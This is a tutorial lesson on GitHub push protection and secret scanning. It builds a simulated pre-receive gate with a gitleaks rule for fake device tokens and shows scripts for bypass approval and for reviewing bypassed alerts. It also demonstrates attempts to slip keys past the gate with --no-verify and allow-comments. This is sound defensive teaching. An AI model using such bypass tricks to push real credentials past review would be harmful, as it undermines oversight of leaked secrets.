<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-14-2-bao-mat-chuoi-cung-ung">GitHub Actions 14.2</a> and <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>: push protection rejects a push containing a key type GitHub recognises. One kind belongs to the pusher's account, the other is enabled by an admin for a whole repository. A secret already in the repository is revoked first and cleaned up later.</p></div>
<p>Those lessons stop at "turn it on". Here we do the job of the person who <strong>operates the gate</strong>: how to fix a block, who may let it through, where the log is, how your own keys get recognised, and what the gate misses.</p>
<p>Analogy: a local hook is you checking your own bag before leaving home. Push protection is the <strong>guard at the company door</strong>: banned items stay out, and anyone asking for an exception signs the book. Secret scanning is the <strong>patrol</strong> inside the warehouse that also searches what came in earlier.</p>

<h3>Three features that people call by one name</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Your machine</span><span class="lz-t">pre-commit hook</span><span class="lz-d">Not part of GitHub. <code>git commit --no-verify</code> skips it.</span></div><div class="lz-step"><span class="lz-k">During git push</span><span class="lz-t">Push protection</span><span class="lz-d">GitHub rejects before the commit enters the repository.</span></div><div class="lz-step"><span class="lz-k">After it is in</span><span class="lz-t">Secret scanning</span><span class="lz-d">Scans and raises alerts for repository maintainers.</span></div><div class="lz-step"><span class="lz-k">Public leak</span><span class="lz-t">Partner notification</span><span class="lz-d">GitHub sends the key to the company that issued it.</span></div></div>
<table><thead><tr><th>Feature</th><th>Question it answers</th><th>Who receives the result</th></tr></thead><tbody>
<tr><td>Push protection</td><td>Does this push carry a key?</td><td>The pusher; admins if someone bypasses</td></tr>
<tr><td>Secret scanning alert (user alert)</td><td>Which keys are already in the repository?</td><td>Maintainers, in the repository's security tab</td></tr>
<tr><td>Partner alert</td><td>Has a key from provider X leaked publicly?</td><td>Provider X. It does not appear in the repository's alert list</td></tr>
</tbody></table>
<p>According to GitHub Docs, secret scanning reads the <strong>whole Git history on all branches</strong>, plus descriptions and comments of issues, pull requests, Discussions, wikis and secret gists. Compared with <code>gitleaks git .</code> in <a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">lesson 2.3</a>, it also reads sources outside the code.</p>

<h3>Who gets it, and where to switch it on</h3>
<p>This changes over time. The table follows documentation read on 2026-12-08; reopen the official page before promising anything to a client.</p>
<table><thead><tr><th>Case</th><th>What you get</th></tr></thead><tbody>
<tr><td>Public repository</td><td>Secret scanning runs automatically, free</td></tr>
<tr><td>Private repository of an organisation</td><td>Needs GitHub Secret Protection (a paid product) on Team or Enterprise Cloud</td></tr>
<tr><td>Repository of a personal account (beyond the free public coverage)</td><td>The docs list only Enterprise Cloud with enterprise-managed users, or Enterprise Server</td></tr>
<tr><td>Push protection <strong>for users</strong></td><td>On by default; stops you pushing keys to <strong>public</strong> repositories; GitHub.com only</td></tr>
<tr><td>Push protection <strong>for repositories</strong></td><td>Off by default; free on public repositories, private ones need paid Secret Protection; enabled by an admin, organisation owner or security manager</td></tr>
</tbody></table>
<p>In the UI: repository → <strong>Settings</strong> → <strong>Advanced Security</strong> → <strong>Secret Protection</strong> → <strong>Enable</strong>, then check the push protection entry on the same page. For yourself: profile picture → Settings → <strong>Code security</strong> → "Push protection for yourself".</p>
<p>With many repositories, use commands. <code>gh</code> is GitHub's command line tool; <code>PATCH /repos/{owner}/{repo}</code> is the API call that edits repository settings.</p>
<p>📄 <code>dso24/bat-push-protection.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Enable secret scanning + push protection on ONE repo you administer, then read the state back.
set -euo pipefail
repo="&#36;{1:?cách dùng: ./bat-push-protection.sh OWNER/REPO}"

gh api --method PATCH "repos/$repo" --silent --input - &lt;&lt;'JSON'
{ "security_and_analysis": {
    "secret_scanning": { "status": "enabled" },
    "secret_scanning_push_protection": { "status": "enabled" } } }
JSON

gh api "repos/$repo" --jq '.security_and_analysis'</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine calls no GitHub account) — on your machine you should see:</strong> run <code>chmod +x dso24/bat-push-protection.sh</code> then <code>dso24/bat-push-protection.sh OWNER/REPO</code> on a repository you administer. The read-back must show <code>secret_scanning</code> and <code>secret_scanning_push_protection</code> as <code>enabled</code>. <strong>Done when:</strong> both are on. If refused, check your plan and permission. Here the script was only checked with shellcheck.</p></div>

<h3>A blocked push: what to read, how to fix</h3>
<p>On the command line GitHub returns the secret type, the commit and the location (file, line), plus a link for requesting to let it through. It shows at most <strong>five</strong> secrets at a time. The fix depends on whether the key is in the <strong>latest commit</strong> or an <strong>earlier one</strong> among the unpushed commits.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Read the location</div><div class="lz-nsub">Which commit and file. Run <code>git log</code> to see how far back it is.</div></div></div><div class="lz-node"><span class="lz-badge">2a</span><div class="lz-nbody"><div class="lz-ntitle">Latest commit</div><div class="lz-nsub">Remove the key from the file → <code>git commit --amend --all</code> → <code>git push</code>.</div></div></div><div class="lz-node"><span class="lz-badge">2b</span><div class="lz-nbody"><div class="lz-ntitle">Earlier commit</div><div class="lz-nsub"><code>git rebase -i COMMIT-ID~1</code>, change <code>pick</code> to <code>edit</code> on the first commit with the key, fix, amend, <code>git rebase --continue</code>.</div></div></div><div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Ask: has the key travelled?</div><div class="lz-nsub">If it was pushed elsewhere, pasted in chat or written to a log, you still revoke it.</div></div></div></div>
<p><strong>Rebase</strong> (rewriting a chain of commits) is only comfortably safe for commits nobody else has pulled. A blocked commit has not reached the repository.</p>

<h3>Hands-on step 1: build your own gate to see the mechanism</h3>
<p>No GitHub account needed. Git has a receiving-side hook called <strong>pre-receive</strong>: it runs on the machine holding the repository, and a non-zero exit rejects the whole push. We pair it with gitleaks. This is a <strong>simulation</strong>, not GitHub's push protection.</p>
<p>You need Node 22, git and gitleaks 8.30.1 from <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab 0.1</a>. Create <code>dso24/</code>, copy the files in, and run commands from its parent folder. <code>zlib.crc32</code> needs Node 22.2 or later. It was run on macOS; on Windows use WSL. Every key is <strong>fake</strong>, generated randomly at run time.</p>
<p>📄 <code>dso24/lib.mjs</code></p>
<pre><code class="language-javascript">// Shared helpers: FAKE LabFlow device tokens, and git that ignores your machine config.
import crypto from 'node:crypto';
import zlib from 'node:zlib';
import { spawnSync } from 'node:child_process';

const ABC = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz';
export const rand = (n) =&gt; Array.from({ length: n }, () =&gt; ABC[crypto.randomInt(62)]).join('');

// the last 6 characters are the CRC32 of the random part, in base 62
export function checksum(body) {
  let n = zlib.crc32(body);
  let out = '';
  for (let i = 0; i &lt; 6; i++) { out = ABC[n % 62] + out; n = Math.floor(n / 62); }
  return out;
}
export function newToken() {
  const body = rand(30);
  return 'lf_' + 'dev_' + body + checksum(body);
}
export const validChecksum = (t) =&gt; checksum(t.slice(7, -6)) === t.slice(-6);
export const mask = (t) =&gt; t.slice(0, 7) + '****';
export const sha256 = (s) =&gt; crypto.createHash('sha256').update(s).digest('hex');

export const gitEnv = {
  ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid',
};
export const run = (cwd, cmd, args, extra = {}) =&gt;
  spawnSync(cmd, args, { cwd, env: { ...gitEnv, ...extra }, encoding: 'utf8' });</code></pre>
<p>📄 <code>dso24/gitleaks.toml</code> — keep the default rules and add one for the IoT device keys of LabFlow (lab booking and equipment loans):</p>
<pre><code class="language-text">title = "LabFlow"

[extend]
useDefault = true

[[rules]]
id = "labflow-device-token"
description = "Token thiet bi IoT cua LabFlow"
regex = '''&#92;b(lf_dev_[0-9A-Za-z]{36})&#92;b'''
secretGroup = 1
keywords = ["lf_dev_"]</code></pre>
<p>📄 <code>dso24/pre-receive.mjs</code> — the gate. It receives lines of "old id, new id, ref name" and scans only the new commits. Its config comes from the gate's own folder, <strong>not</strong> from what is being pushed.</p>
<pre><code class="language-javascript">// HOME-MADE "push protection" on the receiving repository (not GitHub's).
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { sha256 } from './lib.mjs';

const state = process.env.LAB_STATE;
const user = process.env.LAB_USER ?? 'cuong';
const now = Date.now() + Number(process.env.LAB_HOURS_LATER ?? 0) * 3_600_000;
const config = path.join(import.meta.dirname, 'gitleaks.toml');
const read = (f) =&gt; (fs.existsSync(f) ? JSON.parse(fs.readFileSync(f, 'utf8')) : []);
const allowed = read(path.join(state, 'allow.json'));
const blocked = [];

for (const line of fs.readFileSync(0, 'utf8').trim().split('&#92;n')) {
  const [oldSha, newSha] = line.split(' ');
  if (/^0+$/.test(newSha)) continue;                      // branch deletion: nothing to scan
  const range = /^0+$/.test(oldSha) ? &#96;&#36;{newSha} --not --all&#96; : &#96;&#36;{oldSha}..&#36;{newSha}&#96;;
  const r = spawnSync('gitleaks', ['git', '.', '--config', config, &#96;--log-opts=--diff-merges=first-parent &#36;{range}&#96;,
    '--ignore-gitleaks-allow', '--no-banner', '--log-level', 'error', '--exit-code', '7',
    '--report-format', 'json', '--report-path', '-'], { encoding: 'utf8' });
  if (r.status !== 0 &amp;&amp; r.status !== 7) {                 // scanner broke: REJECT
    console.log(&#96;TỪ CHỐI: không quét được (gitleaks &#36;{r.status ?? 'không chạy'})&#96;);
    process.exit(1);
  }
  for (const f of JSON.parse(r.stdout || '[]')) {
    const id = sha256(f.Secret).slice(0, 12);             // keep a fingerprint, never the key
    const pass = allowed.some((a) =&gt; a.id === id &amp;&amp; a.user === user &amp;&amp; a.until &gt; now);
    if (!pass) blocked.push({ id, rule: f.RuleID, at: &#96;&#36;{f.File}:&#36;{f.StartLine}&#96;, commit: f.Commit.slice(0, 7) });
  }
}
if (blocked.length === 0) process.exit(0);

fs.writeFileSync(path.join(state, 'blocked.json'), JSON.stringify(blocked.map((b) =&gt; ({ ...b, user }))));
console.log('PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy');
for (const b of blocked.slice(0, 5)) {
  console.log(&#96;  &#36;{b.rule}  commit &#36;{b.commit}  &#36;{b.at}&#96;);
  console.log(&#96;  muốn cho qua: node dso24/allow.mjs &#36;{b.id} &lt;lý do&gt;&#96;);
}
process.exit(1);</code></pre>
<p>📄 <code>dso24/allow.mjs</code> — the way through. The three reasons and the three-hour window follow GitHub Docs.</p>
<pre><code class="language-javascript">// Let one block through: same pusher, a reason, a 3-hour limit, a log line.
import fs from 'node:fs';
import path from 'node:path';

const REASONS = { used_in_tests: 'đóng', false_positive: 'đóng', will_fix_later: 'MỞ' };
const [id, reason] = process.argv.slice(2);
const state = process.env.LAB_STATE;
const user = process.env.LAB_USER ?? 'cuong';
const file = (n) =&gt; path.join(state, n);
const read = (n) =&gt; (fs.existsSync(file(n)) ? JSON.parse(fs.readFileSync(file(n), 'utf8')) : []);

const hit = read('blocked.json').find((b) =&gt; b.id === id &amp;&amp; b.user === user);
if (!hit) { console.log(&#96;404: không có lần chặn &#36;{id} của người dùng &#36;{user}&#96;); process.exit(1); }
if (!(reason in REASONS)) { console.log(&#96;lý do phải là: &#36;{Object.keys(REASONS).join(' | ')}&#96;); process.exit(1); }

const until = Date.now() + 3 * 3_600_000;
fs.writeFileSync(file('allow.json'), JSON.stringify([...read('allow.json'), { id, user, reason, until }]));
fs.appendFileSync(file('audit.jsonl'), JSON.stringify({
  action: 'bypass', user, reason, rule: hit.rule, at: hit.at, commit: hit.commit, alert: REASONS[reason],
}) + '&#92;n');
console.log(&#96;đã cho &#36;{user} đẩy lại trong 3 giờ; cảnh báo tạo ra ở trạng thái &#36;{REASONS[reason]}&#96;);</code></pre>
<p>📄 <code>dso24/01-chan-push.mjs</code> — a script playing a team member (program messages are in Vietnamese: "ĐẨY ĐƯỢC" = push accepted, "BỊ TỪ CHỐI" = rejected):</p>
<pre><code class="language-javascript">// Build a local "Git server" with pre-receive, then push like a LabFlow teammate.
import fs from 'node:fs';
import path from 'node:path';
import { run, newToken } from './lib.mjs';

const root = path.resolve('tmp/dso24/push');
fs.rmSync(root, { recursive: true, force: true });
const state = path.join(root, 'state');
const server = path.join(root, 'server.git');
const work = path.join(root, 'labflow');
fs.mkdirSync(state, { recursive: true });
run(root, 'git', ['init', '-q', '--bare', '-b', 'main', server]);
const script = path.join(import.meta.dirname, 'pre-receive.mjs');
fs.writeFileSync(path.join(server, 'hooks/pre-receive'),
  &#96;#!/bin/sh&#92;nexec "&#36;{process.execPath}" "&#36;{script}"&#92;n&#96;, { mode: 0o755 });
run(root, 'git', ['clone', '-q', server, work]);

const git = (...a) =&gt; {
  const r = run(work, 'git', a);
  if (r.status !== 0) throw new Error(&#96;git &#36;{a.join(' ')}: &#36;{r.stderr}&#96;);
  return r.stdout.trim();
};
const commit = (file, text, msg) =&gt; {
  fs.writeFileSync(path.join(work, file), text);
  git('add', '-A'); git('commit', '-qm', msg);
};
const lab = (extra) =&gt; ({ LAB_STATE: state, ...extra });
function push(label, args = [], extra = {}) {
  const r = run(work, 'git', ['push', 'origin', 'main', ...args], lab(extra));
  console.log(&#96;&#92;n== &#36;{label} → &#36;{r.status === 0 ? 'ĐẨY ĐƯỢC' : 'BỊ TỪ CHỐI'}&#96;);
  const said = r.stderr.split('&#92;n').filter((l) =&gt; l.startsWith('remote:'));
  for (const l of said) console.log(l.trimEnd());
  return said.join('&#92;n').match(/allow&#92;.mjs (&#92;w+)/)?.[1];
}
function allow(id, reason, user = 'cuong') {
  const r = run(root, process.execPath, [path.join(import.meta.dirname, 'allow.mjs'), id, reason],
    lab({ LAB_USER: user }));
  console.log(&#96;&#92;n== &#36;{user} chạy allow.mjs (&#36;{reason})&#92;n&#36;{r.stdout.trim().replace(id, '&lt;id&gt;')}&#96;);
}
const device = (t) =&gt; &#96;export const DEVICE_TOKEN = "&#36;{t}";&#92;n&#96;;
const fromEnv = 'export const DEVICE_TOKEN = process.env.DEVICE_TOKEN;&#92;n';

console.log('MÔ PHỎNG (không phải GitHub push protection thật) — git và gitleaks chạy thật, luật bỏ qua viết theo tài liệu GitHub');
commit('app.js', 'export const ok = true;&#92;n', 'init');
push('1. commit sạch');

commit('device.js', device(newToken()), 'add iot client');
push('2. khoá nằm ở commit mới nhất');
push('3. thử lại với --no-verify', ['--no-verify']);
fs.writeFileSync(path.join(work, 'device.js'), fromEnv);
git('commit', '-qa', '--amend', '--no-edit');
push('4. sửa tệp rồi commit --amend');

commit('mqtt.js', device(newToken()), 'add mqtt');
commit('mqtt.js', fromEnv, 'read token from env');
push('5. xoá khoá bằng commit SAU');
git('reset', '-q', '--soft', 'origin/main');
git('commit', '-qm', 'add mqtt, token from env');
push('6. gộp lại các commit chưa đẩy');

commit('device.test.js', device(newToken()), 'add test fixture');
const id = push('7. khoá giả cho test');
allow(id, 'used_in_tests', 'ban-cung-nhom');
allow(id, 'used_in_tests');
push('8. đẩy lại sau 4 giờ', [], { LAB_HOURS_LATER: '4' });
push('9. đẩy lại ngay');

commit('db.js', 'export const DB_PASSWORD = "labflow2026";&#92;n', 'add db config');
push('10. mật khẩu tự đặt, không theo mẫu nào');

git('switch', '-qc', 'feature/ota');
commit('ota.js', device(newToken()).replace('&#92;n', ' // gitleaks:allow&#92;n'), 'add ota');
const r = run(work, 'git', ['push', 'origin', 'feature/ota'], lab());
console.log(&#96;&#92;n== 11. nhánh MỚI, dòng khoá gắn gitleaks:allow → &#36;{r.status === 0 ? 'ĐẨY ĐƯỢC' : 'BỊ TỪ CHỐI'}&#96;);
console.log(r.stderr.split('&#92;n').find((l) =&gt; l.includes('labflow'))?.trimEnd() ?? '(không có dòng nào từ máy chủ)');

console.log('&#92;n== state/audit.jsonl');
console.log(fs.readFileSync(path.join(state, 'audit.jsonl'), 'utf8').trim());</code></pre>
<pre><code class="language-bash">node dso24/01-chan-push.mjs</code></pre>
<div class="out">MÔ PHỎNG (không phải GitHub push protection thật) — git và gitleaks chạy thật, luật bỏ qua viết theo tài liệu GitHub

== 1. commit sạch → ĐẨY ĐƯỢC

== 2. khoá nằm ở commit mới nhất → BỊ TỪ CHỐI
remote: PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy
remote:   labflow-device-token  commit ddc324b  device.js:1
remote:   muốn cho qua: node dso24/allow.mjs db5fd67f3e82 &lt;lý do&gt;

== 3. thử lại với --no-verify → BỊ TỪ CHỐI
remote: PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy
remote:   labflow-device-token  commit ddc324b  device.js:1
remote:   muốn cho qua: node dso24/allow.mjs db5fd67f3e82 &lt;lý do&gt;

== 4. sửa tệp rồi commit --amend → ĐẨY ĐƯỢC

== 5. xoá khoá bằng commit SAU → BỊ TỪ CHỐI
remote: PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy
remote:   labflow-device-token  commit 8142d3a  mqtt.js:1
remote:   muốn cho qua: node dso24/allow.mjs 0715c95158b2 &lt;lý do&gt;

== 6. gộp lại các commit chưa đẩy → ĐẨY ĐƯỢC

== 7. khoá giả cho test → BỊ TỪ CHỐI
remote: PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy
remote:   labflow-device-token  commit c47b1dd  device.test.js:1
remote:   muốn cho qua: node dso24/allow.mjs 9ae9db059dbb &lt;lý do&gt;

== ban-cung-nhom chạy allow.mjs (used_in_tests)
404: không có lần chặn &lt;id&gt; của người dùng ban-cung-nhom

== cuong chạy allow.mjs (used_in_tests)
đã cho cuong đẩy lại trong 3 giờ; cảnh báo tạo ra ở trạng thái đóng

== 8. đẩy lại sau 4 giờ → BỊ TỪ CHỐI
remote: PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy
remote:   labflow-device-token  commit c47b1dd  device.test.js:1
remote:   muốn cho qua: node dso24/allow.mjs 9ae9db059dbb &lt;lý do&gt;

== 9. đẩy lại ngay → ĐẨY ĐƯỢC

== 10. mật khẩu tự đặt, không theo mẫu nào → ĐẨY ĐƯỢC

== 11. nhánh MỚI, dòng khoá gắn gitleaks:allow → BỊ TỪ CHỐI
remote:   labflow-device-token  commit 7e695e3  ota.js:1

== state/audit.jsonl
{"action":"bypass","user":"cuong","reason":"used_in_tests","rule":"labflow-device-token","at":"device.test.js:1","commit":"c47b1dd","alert":"đóng"}</div>
<p>The script runs the suggested <code>allow.mjs</code> command for you in round 7. To type it yourself after the script has finished, <strong>do not copy an id printed in round 2, 5 or 7</strong>: every block overwrites <code>blocked.json</code>, so the file only holds the last one (round 11) and an older id gets <code>404</code>. The round 11 id is not printed, so read it from the file:</p>
<pre><code class="language-bash">cat tmp/dso24/push/state/blocked.json                          <span class="tok-comment"># copy the value of the "id" field</span>
LAB_STATE=tmp/dso24/push/state node dso24/allow.mjs ID used_in_tests   <span class="tok-comment"># replace ID with the value you copied</span></code></pre>
<p>Round by round:</p>
<table><thead><tr><th>Round</th><th>What it shows</th></tr></thead><tbody>
<tr><td>2 and 3</td><td>Round 3 proves only this: a client-side flag has no effect on <code>pre-receive</code> on the receiving side. The demo installs no hook on the pushing machine.</td></tr>
<tr><td>4</td><td>Key in the latest commit: amending is enough.</td></tr>
<tr><td>5</td><td>A later commit removes the key, but the earlier commit still carries it in the same push. Still blocked.</td></tr>
<tr><td>6</td><td><code>git reset --soft origin/main</code> keeps the files and squashes the unpushed commits. Simpler than rebase, but you lose the commit split.</td></tr>
<tr><td>7–9</td><td>A teammate cannot allow it for you; the allowance expires after three hours. (Round 8 fakes "4 hours later" with <code>LAB_HOURS_LATER</code>.)</td></tr>
<tr><td>10</td><td>A home-made password gets through: the machine blocks only what it has a pattern for.</td></tr>
<tr><td>11</td><td>A <code>gitleaks:allow</code> comment written by the pusher has no effect thanks to <code>--ignore-gitleaks-allow</code>.</td></tr>
</tbody></table>
<p><strong>One name, <code>--no-verify</code>, two different effects.</strong> The flag only skips the hooks of the command that carries it:</p>
<table><thead><tr><th>Command</th><th>Hooks skipped on your machine</th><th>The pre-commit hook from lesson 2.2</th></tr></thead><tbody>
<tr><td><code>git commit --no-verify</code></td><td><code>pre-commit</code> (and <code>commit-msg</code>)</td><td><strong>Skipped</strong>: the key gets into a commit</td></tr>
<tr><td><code>git push --no-verify</code></td><td><code>pre-push</code> only</td><td>Unaffected: it already ran at commit time</td></tr>
</tbody></table>
<p>Example: pre-commit blocks you, you type <code>git commit --no-verify</code> and then <code>git push</code>. The key has made it past your machine, and only the gate on the receiving side is left. Neither flag reaches that gate.</p>
<p>The simulation <strong>leaves out</strong>: GitHub has its own patterns, lets you through on a web page (open the link, same account that pushed), and also blocks web UI edits, file uploads and REST API writes. The simulation has no size or time limits either.</p>

<h3>Bypass with a reason, and with a log</h3>
<p><strong>Bypass</strong> (skipping the block) is necessary: sometimes the string really is a fake test key. By default <strong>anyone with write access can bypass</strong> by picking a reason, then must push again within three hours.</p>
<table><thead><tr><th>Button on GitHub</th><th>Meaning</th><th>Alert created</th></tr></thead><tbody>
<tr><td>It's used in tests</td><td>Test data</td><td>Closed, resolved as "used in tests"</td></tr>
<tr><td>It's a false positive</td><td>Not actually a key</td><td>Closed, resolved as "false positive"</td></tr>
<tr><td>I'll fix it later</td><td>Will fix later</td><td><strong>Open</strong>, waiting for someone</td></tr>
</tbody></table>
<p>Easy to miss: with only <strong>user</strong> push protection (repository not enabled), bypassing <strong>creates no alert</strong>. For a trail, enable it on the repository.</p>
<p>Stricter teams use <strong>delegated bypass</strong>: the pusher only <em>requests</em>, a designated person <em>approves</em>. Requests expire after 7 days. Approvers include organisation owners, security managers, and teams or roles on the bypass list. An <strong>exemption</strong> lets one actor skip scanning altogether; the docs reserve it for trusted automation such as migration bots.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Pusher</span><span class="lz-t">Blocked, sends a request</span><span class="lz-d">States what the string is and why it must go up.</span></div><div class="lz-step"><span class="lz-k">Reviewer</span><span class="lz-t">Approves or denies</span><span class="lz-d">Checks whether the key is real and still live.</span></div><div class="lz-step"><span class="lz-k">Trail</span><span class="lz-t">Audit log + alert</span><span class="lz-d">Who asked, who approved, when.</span></div></div>
<p>The organisation <strong>audit log</strong> has the event <code>secret_scanning_push_protection.bypass</code>. The alert REST API has <code>push_protection_bypassed</code>, <code>push_protection_bypassed_by</code>, <code>push_protection_bypassed_at</code>, <code>resolution</code> and <code>validity</code> (is the key still live: <code>active</code>, <code>inactive</code>, <code>unknown</code>).</p>
<div class="callout warn"><p><strong><code>validity</code> is not there by default.</strong> You have to enable <strong>validity checks</strong>: repository → Settings → Advanced Security → Secret Protection → Validity checks → Enable (organisation owners and enterprise admins can enable it across repositories). Not every secret type can be checked. <code>unknown</code> <strong>does not mean the key is dead</strong>, only that nobody knows. For example, your <code>lf_dev_</code> key matched by a custom pattern: do not wait for GitHub to say whether it is alive, look it up in the system that issued it.</p></div>
<p>A log nobody reads is useless. Write a periodic review:</p>
<p>📄 <code>dso24/lay-canh-bao.sh</code> — <code>hide_secret=true</code> keeps key values out of the downloaded file:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Download alerts WITHOUT secret values, one JSON per line.
set -euo pipefail
repo="&#36;{1:?cách dùng: ./lay-canh-bao.sh OWNER/REPO}"
gh api --paginate "repos/$repo/secret-scanning/alerts?per_page=100&amp;hide_secret=true" &#92;
  --jq '.[] | @json' &gt; alerts.ndjson</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine calls no GitHub account) — on your machine you should see:</strong> after <code>chmod +x dso24/lay-canh-bao.sh</code> and <code>dso24/lay-canh-bao.sh OWNER/REPO</code>, a file <code>alerts.ndjson</code> with one alert per line and no field holding the key value. A classic token needs the <code>repo</code> or <code>security_events</code> scope. <strong>Done when:</strong> the line count matches the alerts you see on the web (closed ones included).</p></div>
<p>📄 <code>dso24/ra-bypass.mjs</code></p>
<pre><code class="language-javascript">// Review bypasses: read alerts (one JSON per line, field names from GitHub's REST API).
import fs from 'node:fs';

const [file, nowArg] = process.argv.slice(2);
const now = nowArg ? Date.parse(nowArg) : Date.now();
const alerts = fs.readFileSync(file, 'utf8').split('&#92;n').filter(Boolean).map((l) =&gt; JSON.parse(l));
if (alerts.some((a) =&gt; 'secret' in a)) console.log('CẢNH BÁO: tệp chứa cả giá trị khoá — thêm hide_secret=true');

let todo = 0;
const manual = [];
for (const a of alerts) {
  const why = [];
  if (a.state === 'open') why.push('còn mở');
  if (a.validity === 'active' &amp;&amp; a.resolution !== 'revoked') why.push('khoá còn sống');
  if (why.length === 0) {
    // closed after a bypass, key status unknown: list it for a human
    if (a.push_protection_bypassed &amp;&amp; a.resolution !== 'revoked' &amp;&amp; !['active', 'inactive'].includes(a.validity)) manual.push(a);
    continue;
  }
  todo++;
  const who = a.push_protection_bypassed
    ? &#96;bỏ qua bởi &#36;{a.push_protection_bypassed_by.login}, &#96; +
      &#96;&#36;{Math.floor((now - Date.parse(a.push_protection_bypassed_at)) / 86_400_000)} ngày trước&#96;
    : 'không qua bypass';
  console.log(&#96;#&#36;{a.number} &#36;{a.secret_type} | &#36;{a.resolution ?? 'chưa kết luận'} | &#36;{who} | &#36;{why.join(', ')}&#96;);
}
console.log(&#96;&#36;{todo}/&#36;{alerts.length} cảnh báo cần người nhận việc&#96;);
for (const a of manual) {
  console.log(&#96;xem tay: #&#36;{a.number} &#36;{a.secret_type} | &#36;{a.resolution} | bỏ qua bởi &#36;{a.push_protection_bypassed_by?.login} | validity unknown&#96;);
}
process.exitCode = todo ? 1 : 0;</code></pre>
<p>📄 <code>dso24/alerts.mau.ndjson</code> — four <strong>hand-written</strong> alerts for practice:</p>
<pre><code class="language-json">{"number":1,"state":"resolved","resolution":"used_in_tests","secret_type":"labflow_device_token","validity":"unknown","push_protection_bypassed":true,"push_protection_bypassed_by":{"login":"dev-a"},"push_protection_bypassed_at":"2026-12-01T03:10:00Z"}
{"number":2,"state":"open","resolution":null,"secret_type":"github_personal_access_token","validity":"active","push_protection_bypassed":true,"push_protection_bypassed_by":{"login":"dev-b"},"push_protection_bypassed_at":"2026-12-04T09:00:00Z"}
{"number":3,"state":"open","resolution":null,"secret_type":"labflow_device_token","validity":"unknown","push_protection_bypassed":false,"push_protection_bypassed_by":null,"push_protection_bypassed_at":null}
{"number":4,"state":"resolved","resolution":"false_positive","secret_type":"github_personal_access_token","validity":"active","push_protection_bypassed":true,"push_protection_bypassed_by":{"login":"dev-a"},"push_protection_bypassed_at":"2026-12-07T16:30:00Z"}</code></pre>
<p>📄 <code>dso24/04-ra-bypass.mjs</code> — runs the script above on the sample with a fixed "now", so you get exactly this result:</p>
<pre><code class="language-javascript">// SIMULATED data: alerts.mau.ndjson is hand-written, NOT from GitHub.
import path from 'node:path';
import { run } from './lib.mjs';
const here = import.meta.dirname;
console.log('MÔ PHỎNG (dữ liệu tự viết, không phải GitHub thật) — tên trường theo REST API secret scanning');
const r = run(here, process.execPath, [path.join(here, 'ra-bypass.mjs'), 'alerts.mau.ndjson', '2026-12-08T00:00:00Z']);
process.stdout.write(r.stdout + r.stderr);
console.log(&#96;mã thoát: &#36;{r.status}&#96;);</code></pre>
<pre><code class="language-bash">node dso24/04-ra-bypass.mjs</code></pre>
<div class="out">MÔ PHỎNG (dữ liệu tự viết, không phải GitHub thật) — tên trường theo REST API secret scanning
#2 github_personal_access_token | chưa kết luận | bỏ qua bởi dev-b, 3 ngày trước | còn mở, khoá còn sống
#3 labflow_device_token | chưa kết luận | không qua bypass | còn mở
#4 github_personal_access_token | false_positive | bỏ qua bởi dev-a, 0 ngày trước | khoá còn sống
3/4 cảnh báo cần người nhận việc
xem tay: #1 labflow_device_token | used_in_tests | bỏ qua bởi dev-a | validity unknown
mã thoát: 1</div>
<p>Look at <code>#4</code>: somebody chose "false positive" but the key is <code>active</code>. The alert is closed, so an "open only" list no longer shows it. That is the first bypass to review. The script exits 1 while work remains, so it fits a scheduled job.</p>
<p><code>#1</code> lands in the "check by hand" group (<code>xem tay</code> in the output): closed after a bypass, but its <code>validity</code> is <code>unknown</code>. Without validity checks enabled, a case like <code>#4</code> would also fall into this group, so a reviewer has to open each one and check with whoever issued the key. This group does not make the script exit 1, because a fake test string may stay <code>unknown</code> forever and the scheduled job would stay red.</p>
<p>To review the real data you downloaded with <code>lay-canh-bao.sh</code>, give that file to the same script, with no timestamp (it uses the current time). Run it from the directory where you ran the download:</p>
<pre><code class="language-bash">node dso24/ra-bypass.mjs alerts.ndjson      <span class="tok-comment"># the file lay-canh-bao.sh wrote</span></code></pre>
<div class="pitfall co-tieu-de"><p><strong>Trap — "I picked I'll fix it later, I'll deal with it."</strong> From that moment the key is in repository history. An open alert revokes nothing. Avoid it: bypassing a real key means opening a revocation task the same day, with an owner. And never pick "false positive" just to make the alert vanish.</p></div>

<h3>Partners revoking keys: the mechanism and its limit</h3>
<p>The <strong>secret scanning partner program</strong>: a key issuer registers a pattern and a receiving address with GitHub. When a matching key leaks in a public place, GitHub sends it to them. Like someone who finds your bank card telling the bank directly.</p>
